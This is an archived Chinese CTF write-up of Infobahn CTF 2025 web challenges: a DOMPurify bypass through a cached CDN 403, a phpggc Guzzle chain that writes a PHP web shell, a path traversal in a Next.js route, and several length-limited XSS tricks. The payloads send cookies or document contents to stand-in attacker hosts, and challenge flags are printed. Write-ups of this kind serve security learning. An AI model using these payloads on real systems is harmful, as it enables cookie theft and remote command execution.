---
title: Infobahn CTF 2025
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/infobahn-ctf-2025-wp
published_at: '2025-11-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: Sandbox Viewer 未解出，赛后复现 给了个iframe，任意写srcdoc然后删除 let iframe = document.getElementById('safe'); iframe.srcdoc = key;
  iframe.onload = () => { iframe.re
license: 版权归原作者所有
content_hash: sha256:bc76e228df64273b6c40a394126cd5253ac56c65fac71433a4e09625ff3eb430
---

> **原文标题**：Infobahn CTF 2025
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/infobahn-ctf-2025-wp>
> **发布日期**：2025-11-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-11-12*

更新于
*2025-11-
12*

作者
*ENOCH*

*17~22 分钟*
阅读

## **Sandbox Viewer**

> 未解出，赛后复现

给了个iframe，任意写srcdoc然后删除

```javascript
let iframe = document.getElementById('safe');
iframe.srcdoc = key;
iframe.onload = () => {
  iframe.remove();
}
```

而且dompurify是延迟一秒加载

而且如果加载失败会直接写入unsafe内容

```javascript
const s = document.createElement('script');
s.src = '<https://cdnjs.cloudflare.com/ajax/libs/dompurify/3.2.4/purify.min.js>';
s.referrerPolicy = 'no-referrer';
setTimeout(() => {
    s.onload = () => {
        if (window.DOMPurify) {
            const clean = window.DOMPurify.sanitize(key);
            appendUnsafe(clean);
        }
    };
    s.onerror = () => {
        appendUnsafe(key);
    };
    document.head.appendChild(s);
}, 1000);
```

需要通过iframe让dompurify无法加载，进入onerror分支

`<iframe id="safe" sandbox="allow-same-origin" srcdoc="<h1>Hello</h1>"></iframe>`

iframe有sandbox属性`allow-same-origin`

预期解法使用了浏览器的缓存措施和CDN的安全策略

dompurify 是从 Cloudflare CDN 加载的（使用 Cloudflare WAF），如果 WAF 看到危险的 referrer 头信息，它将返回 403

如果在加载dompurify之前，通过添加危险referrer 头引入dompurify，Cloudflare CDN会返回403并被浏览器缓存。下一次加载的时候便会读取缓存

```html
<img src="https://cdnjs.cloudflare.com/ajax/libs/dompurify/3.2.4/purify.min.js" referrerpolicy="unsafe-url" onerror="location='https://yourserver/?'+document.cookie">
```

> 为啥写不出来呢，因为我浏览器控制台打开的时候，默认选择了禁用缓存
>
> 因此测试的时候没成功

## **Padoru Pwn Parade**

一个非预期罢了

phpgcc有条链子能用：`Guzzle/FW1 4.0.0-rc.2 <= 7.5.0+`

```auto
#./phpggc Guzzle/FW1 shell.php shell.php -b
<?php system($_GET[0]); ?>
TzozMToiR3V6emxlSHR0cFxDb29raWVcRmlsZUNvb2tpZUphciI6NDp7czozNjoiAEd1enpsZUh0dHBcQ29va2llXENvb2tpZUphcgBjb29raWVzIjthOjE6e2k6MDtPOjI3OiJHdXp6bGVIdHRwXENvb2tpZVxTZXRDb29raWUiOjE6e3M6MzM6IgBHdXp6bGVIdHRwXENvb2tpZVxTZXRDb29raWUAZGF0YSI7YTozOntzOjc6IkV4cGlyZXMiO2k6MTtzOjc6IkRpc2NhcmQiO2I6MDtzOjU6IlZhbHVlIjtzOjI2OiI8P3BocCBzeXN0ZW0oJF9HRVRbMF0pOyA/PiI7fX19czozOToiAEd1enpsZUh0dHBcQ29va2llXENvb2tpZUphcgBzdHJpY3RNb2RlIjtOO3M6NDE6IgBHdXp6bGVIdHRwXENvb2tpZVxGaWxlQ29va2llSmFyAGZpbGVuYW1lIjtzOjk6InNoZWxsLnBocCI7czo1MjoiAEd1enpsZUh0dHBcQ29va2llXEZpbGVDb29raWVKYXIAc3RvcmVTZXNzaW9uQ29va2llcyI7YjoxO30=
/shell.php?0=/readflag
infobahnctf{217ab6434380c893a54450e0d72f2231}
```

据说预期解是0day?!

## **PatchNotes CMS**

又一个非预期

```javascript
'use server';
import { NextResponse } from 'next/server';
import fs from 'fs/promises';
import path from 'path';

const ALLOWED = ['.json', '.txt'];
const BASE_DIR = '/tmp/data';

export async function GET(req: Request) {
  try {
    const url = new URL(req.url);
    const file = url.searchParams.get('file') || '';

    if (!file) {
      return NextResponse.json({ error: 'file param required' }, { status: 400 });
    }

    const okExt = ALLOWED.some(ext => file.endsWith(ext));
    if (!okExt) {
      return NextResponse.json({ error: 'extension not allowed' }, { status: 400 });
    }

    if (!BASE_DIR) {
      return NextResponse.json({ error: 'data directory not found' }, { status: 500 });
    }

    const fullPath = path.join(BASE_DIR, file);

    let raw: Buffer | null = null;
    try {
      raw = await fs.readFile(fullPath);
    } catch (e: any) {
      return NextResponse.json({ error: 'file not found' }, { status: 404 });
    }

    const text = raw.toString('utf8');
    if (file.endsWith('.json')) {
      try {
        const json = JSON.parse(text);
        return NextResponse.json({ filename: file, content: text, json });
      } catch {
        return NextResponse.json({ filename: file, content: text });
      }
    }

    return NextResponse.json({ filename: file, content: text });
  } catch (e: any) {
    return NextResponse.json({ error: 'internal' }, { status: 500 });
  }
}
```

这里只检查了后缀，但是存在路径穿越，直接读取flag即可`../../../flag.txt`

## **bitset系列**

### 非预期

```auto
https://bitset-web.challs.infobahnc.tf/run.sh
```

直接可以看到三个flag

```shellscript
#!/bin/bash

cd /app || exit
export FLAG1='infobahn{1eT5_seE_whO_rE4Ds_th3_Php_docs}'
export FLAG2='infobahn{d1d_YOU_fINd_oUt_THI5_P4y10@D_From_por75wiG6Er}'
export FLAG3='infobahn{C0NgR@tS_you_aR3_A_SEnior_1n73Rn_IN_BEGInNeR}'
bun /app/server.js
```

### **bitset-revenge**

`https://bitset-revenge-web.challs3.infobahnc.tf/bot?url=http://x' onerror="locationhttp://attacker?c=${document.cookie}"`

单引号闭合后使用onerror插入js语句，不能用右括号，故location带出

### **bitsets-revenge**

`` http://'onerror="setTimeout`d=document,s='';for(k in d\\x29s+=k+d[k];location='<http://IP>:PORT/?'+s`" ``

用setTimeout包裹js模板，其中\x29会被还原成`)`

注意最终长度小于111即可

### **bitsetsy-revenge**

> le0n佬的思路

由于flag3限制55字符，根据flag2的解法根本不可能压缩到这么短

但是看flag插入方式的实现，可以看到

```javascript
				if (flag23) {
          await p.evaluateOnNewDocument(flag => {
            if (location.hostname == "127.0.0.1") {
              document["flag" + Math.random().toString(36).slice(2)] = flag;
            }
          }, flag23);
        }
        await p.goto(bot, { waitUntil: "domcontentloaded", timeout: 8000 });
        await new Promise(r => setTimeout(r, 3000));
        await b.close();
        return new Response("Cool image (●'◡'●)");
```

可以看到有await，只要location.hostname满足条件就会插值，所以我们可以跳转到其他url然后污染window.name来存储恶意js，最后跳转回127.0.0.1，并且执行window.name里的代码

```html
<html>
<script>
window.name="location='http://attacker.html/c?'+Object.values(document)";
location="http://127.0.0.1:6969/?url=http://'onerror='setTimeout`eval(name%5Cx29`";
</script>
</html>
```

> 后续有时间继续复现其他题目，这比赛题目质量挺不错

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

RCTF 2025 wp](/archives/rctf-2025-wp)
[上一篇

XCTF final 2025 N1Star web wp](/archives/xctf-final-wp)
